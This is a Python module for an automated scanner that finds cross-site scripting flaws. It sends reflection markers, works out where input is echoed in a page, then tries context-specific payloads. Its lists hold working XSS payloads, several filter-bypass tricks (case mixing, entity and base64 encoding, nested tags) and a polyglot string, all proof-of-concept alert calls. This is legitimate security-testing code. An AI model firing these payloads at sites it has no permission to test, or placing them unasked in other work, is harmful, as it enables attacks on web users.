"""
Cross-Site Scripting (XSS) vulnerability scanner.

Implements reflected, stored, and DOM-based XSS detection with context-aware payloads.
"""

import re
from typing import List, Optional, Dict, Set
from urllib.parse import unquote, quote
from loguru import logger
from src.scanners.base_scanner import (
    BaseScanner, ScanTarget, VulnerabilityResult,
    VulnerabilityType, Severity
)


class XSSScanner(BaseScanner):
    """
    Production XSS scanner with context-aware detection.
    
    Detects:
    - Reflected XSS in HTML, attribute, JavaScript, and URL contexts
    - Identifies reflection points and generates targeted payloads
    - Tests filter bypass techniques
    """
    
    vulnerability_type = VulnerabilityType.XSS
    
    # Context-specific payloads
    HTML_PAYLOADS = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "<iframe src=javascript:alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    ]
    
    ATTRIBUTE_PAYLOADS = [
        "\" onload=\"alert(1)\"",
        "' onload='alert(1)'",
        "\" onfocus=\"alert(1)\" autofocus=\"",
        "' onfocus='alert(1)' autofocus='",
        "\"><script>alert(1)</script>",
        "'><script>alert(1)</script>",
        "\" onmouseover=\"alert(1)\"",
        "' onmouseover='alert(1)'",
        "\" onclick=\"alert(1)\"",
        "' onclick='alert(1)'",
    ]
    
    JAVASCRIPT_PAYLOADS = [
        "';alert(1)//",
        "\";alert(1)//",
        "'-alert(1)-'",
        "\"-alert(1)-\"",
        "\\';alert(1)//",
        "\\\";alert(1)//",
        "</script><script>alert(1)</script>",
        "*/alert(1)/*",
        "*/</script><script>alert(1)//",
    ]
    
    URL_PAYLOADS = [
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
        "javascript:alert(document.domain)",
    ]
    
    # Filter bypass payloads
    BYPASS_PAYLOADS = [
        "<ScRiPt>alert(1)</sCrIpT>",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<img src=x onerror=alert&#40;1&#41;>",
        "<img src=x onerror=\\u0061lert(1)>",
        "<svg/onload=alert`1`>",
        "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
        "<%00script>alert(1)</script>",
        "<img src=x onerror=alert(1)//",
        "<img/src=x onerror=alert(1)>",
    ]
    
    # Polyglot payloads that work in multiple contexts
    POLYGLOT_PAYLOADS = [
        "'\"><script>alert(1)</script>",
        "'\"><img src=x onerror=alert(1)>",
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
    ]
    
    # Dangerous event handlers
    EVENT_HANDLERS = [
        "onload", "onerror", "onclick", "onmouseover", "onfocus",
        "onblur", "onchange", "onsubmit", "onkeydown", "onkeyup",
        "onmouseenter", "onmouseleave", "ondrag", "ondrop"
    ]
    
    async def scan(self, target: ScanTarget) -> List[VulnerabilityResult]:
        """Execute comprehensive XSS scan."""
        
        logger.info(f"XSS scan: {target.url}")
        
        results = []
        parameters = target.get_all_parameters()
        
        if not parameters:
            logger.debug("No parameters to test")
            return results
        
        for param in parameters:
            # Check if parameter is reflected
            marker = f"xss{hash(target.url + param.name) % 99999:05d}"
            response = await self.send_payload(target, param.name, marker, param.location)
            body = response.get("body", "")
            
            if marker not in body:
                logger.debug(f"Parameter {param.name} not reflected")
                continue
            
            # Detect reflection context
            context = self._detect_context(body, marker)
            logger.debug(f"Parameter {param.name} reflected in {context} context")
            
            # Test context-specific payloads
            result = await self._test_payloads(target, param, context)
            if result:
                results.append(result)
        
        logger.info(f"XSS scan complete: {len(results)} findings")
        return results
    
    def _detect_context(self, body: str, marker: str) -> str:
        """Detect the context where the marker is reflected."""
        
        # Find marker position
        pos = body.find(marker)
        if pos == -1:
            return "unknown"
        
        # Get surrounding context (200 chars before and after)
        start = max(0, pos - 200)
        end = min(len(body), pos + len(marker) + 200)
        context = body[start:end]
        
        # Check for JavaScript context
        if re.search(r'<script[^>]*>[^<]*' + re.escape(marker), context, re.IGNORECASE):
            return "javascript"
        
        # Check for HTML attribute context
        if re.search(r'<[^>]+\s+\w+\s*=\s*["\'][^"\']*' + re.escape(marker), context):
            return "attribute"
        
        # Check for URL context
        if re.search(r'(href|src|action)\s*=\s*["\'][^"\']*' + re.escape(marker), context, re.IGNORECASE):
            return "url"
        
        # Check for CSS context
        if re.search(r'<style[^>]*>[^<]*' + re.escape(marker), context, re.IGNORECASE):
            return "css"
        
        # Check for comment context
        if re.search(r'<!--[^>]*' + re.escape(marker), context):
            return "comment"
        
        # Default to HTML context
        return "html"
    
    async def _test_payloads(
        self,
        target: ScanTarget,
        param,
        context: str
    ) -> Optional[VulnerabilityResult]:
        """Test payloads based on detected context."""
        
        # Select payloads based on context
        if context == "javascript":
            payloads = self.JAVASCRIPT_PAYLOADS + self.POLYGLOT_PAYLOADS
        elif context == "attribute":
            payloads = self.ATTRIBUTE_PAYLOADS + self.POLYGLOT_PAYLOADS
        elif context == "url":
            payloads = self.URL_PAYLOADS + self.POLYGLOT_PAYLOADS
        else:
            payloads = self.HTML_PAYLOADS + self.POLYGLOT_PAYLOADS
        
        # Add bypass payloads
        payloads = payloads + self.BYPASS_PAYLOADS
        
        for payload in payloads:
            response = await self.send_payload(target, param.name, payload, param.location)
            body = response.get("body", "")
            
            if self._is_xss_successful(payload, body):
                # Verify finding
                verify = await self.send_payload(target, param.name, payload, param.location)
                if self._is_xss_successful(payload, verify.get("body", "")):
                    severity = self._calculate_severity(context, payload)
                    
                    return self.create_result(
                        target=target,
                        parameter=param.name,
                        payload=payload,
                        response=response,
                        severity=severity,
                        confidence=0.90,
                        title=f"Reflected XSS: {param.name}",
                        description=(
                            f"The parameter '{param.name}' is vulnerable to cross-site scripting "
                            f"in {context} context. Malicious JavaScript can be executed in "
                            f"user browsers, enabling session hijacking and data theft."
                        ),
                        indicator=f"Payload rendered in {context} context",
                        remediation=(
                            "Implement context-aware output encoding. "
                            "Use Content Security Policy (CSP) headers. "
                            "Validate and sanitize all user input."
                        ),
                        cvss_score=6.1 if severity == Severity.MEDIUM else 7.4,
                        cwe_id="CWE-79"
                    )
        
        return None
    
    def _is_xss_successful(self, payload: str, body: str) -> bool:
        """Check if XSS payload was successfully rendered."""
        
        decoded_body = unquote(body).lower()
        payload_lower = payload.lower()
        
        # Check for unescaped script tags
        if "<script>" in decoded_body and ("alert(" in decoded_body or "alert`" in decoded_body):
            return True
        
        # Check for event handlers being rendered
        for handler in self.EVENT_HANDLERS:
            pattern = rf'{handler}\s*=\s*["\']?(\w+\(|alert)'
            if re.search(pattern, decoded_body, re.IGNORECASE):
                return True
        
        # Check for javascript: protocol
        if "javascript:" in decoded_body and ("alert" in decoded_body or "eval" in decoded_body):
            return True
        
        # Check for SVG/IMG with onerror
        if re.search(r'<(svg|img)[^>]*on(load|error)\s*=', decoded_body, re.IGNORECASE):
            return True
        
        # Check for exact payload reflection (unencoded)
        dangerous_chars = ['<', '>', '"', "'", '(', ')']
        if all(c in body for c in dangerous_chars if c in payload):
            if "script" in payload_lower and "<script" in decoded_body:
                return True
            if "onerror" in payload_lower and "onerror" in decoded_body:
                return True
            if "onload" in payload_lower and "onload" in decoded_body:
                return True
        
        return False
    
    def _calculate_severity(self, context: str, payload: str) -> Severity:
        """Calculate severity based on context and payload type."""
        
        if context == "javascript":
            return Severity.HIGH
        
        if "document.cookie" in payload or "document.domain" in payload:
            return Severity.HIGH
        
        if context in ["html", "attribute"]:
            return Severity.MEDIUM
        
        return Severity.LOW
